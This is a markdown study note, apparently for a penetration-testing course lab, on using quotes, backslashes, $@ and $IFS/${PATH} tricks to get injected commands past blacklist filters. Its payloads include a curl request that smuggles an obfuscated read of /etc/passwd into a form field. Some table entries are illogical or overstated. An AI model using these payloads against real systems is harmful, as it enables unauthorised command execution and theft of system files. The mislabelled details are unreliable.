```markdown
---
tags:
  - cpts
  - penetration-testing
  - "Command Obfuscation"
date: "{{DATE}}"
status: complete
difficulty: intermediate
---

# Bypassing Blacklisted Commands

> **🎯 Objective:** Learn techniques to bypass command blacklists using obfuscation methods.

---

## 📋 Overview

We have discussed various methods for bypassing single-character filters. However, there are different methods when it comes to bypassing blacklisted commands. A command blacklist usually consists of a set of words, and if we can obfuscate our commands and make them look different, we may be able to bypass the filters.

**Key Concepts:**
- Command Obfuscation
- Quote Injection
- Backslash Escaping
- Positional Parameters

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Test for command blacklists
curl -X POST http://target.com/check --data "ip=whoami"
```

### Service-Specific Enumeration
```bash
# Enumerate potential obfuscation methods
curl -X POST http://target.com/check --data "ip=c'a't$IFS${PATH:0:1}etc${PATH:0:1}passwd"
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Command Blacklist Filter Active | Prevents command execution | High |
| Environment Variable Usage Allowed | Can be used to bypass filters | Medium |

### Misconfiguration Checklist
- [ ] Command blacklist filter active
- [ ] Environment variables allowed in input

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Quote Injection (Linux & Windows)
```bash
# Obfuscated command with single quotes
w'h'o'am'i
```

### Attack Vector 2: Backslash Escaping (Linux)
```bash
# Obfuscated command with backslashes
w\ho\am\i
```

### Attack Vector 3: Positional Parameter ($@) (Linux)
```bash
# Obfuscated command using positional parameters
who$@ami
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Read flag.txt in user's home directory
c'a't$IFS${PATH:0:1}home${PATH:0:1}user${PATH:0:1}flag.txt
```

### Persistence & Lateral Movement
N/A

---

## 🗺️ Exam Mental Model

```text
Command Obfuscation -> Quote Injection (Linux/Windows) -> Backslash Escaping (Linux) -> Positional Parameter ($@) (Linux)
```

> [!SUCCESS] Command Obfuscation Rule of Thumb
> Use quote injection and backslashes to bypass command blacklists.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Quote Injection | Monitor for unusual character patterns in commands | Implement strict input validation |
| Backslash Escaping | Detect escaped characters in commands | Use regex filters to block common escape sequences |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Command obfuscation can bypass blacklisted command filters.
> 2. Quote injection works universally on both Linux and Windows.
> 3. Backslash escaping is effective in Linux environments.

---

## 🔗 Related Topics

- [[Command Injection]]
- [[Environment Variables]]
- [[Input Validation]]

---

## 🧪 Practice

- [ ] HTB Room: Command Obfuscation Lab
- [ ] CTF Challenge: Bypassing Filters with Obfuscation
- [ ] Reproduce exploit manually without tools
```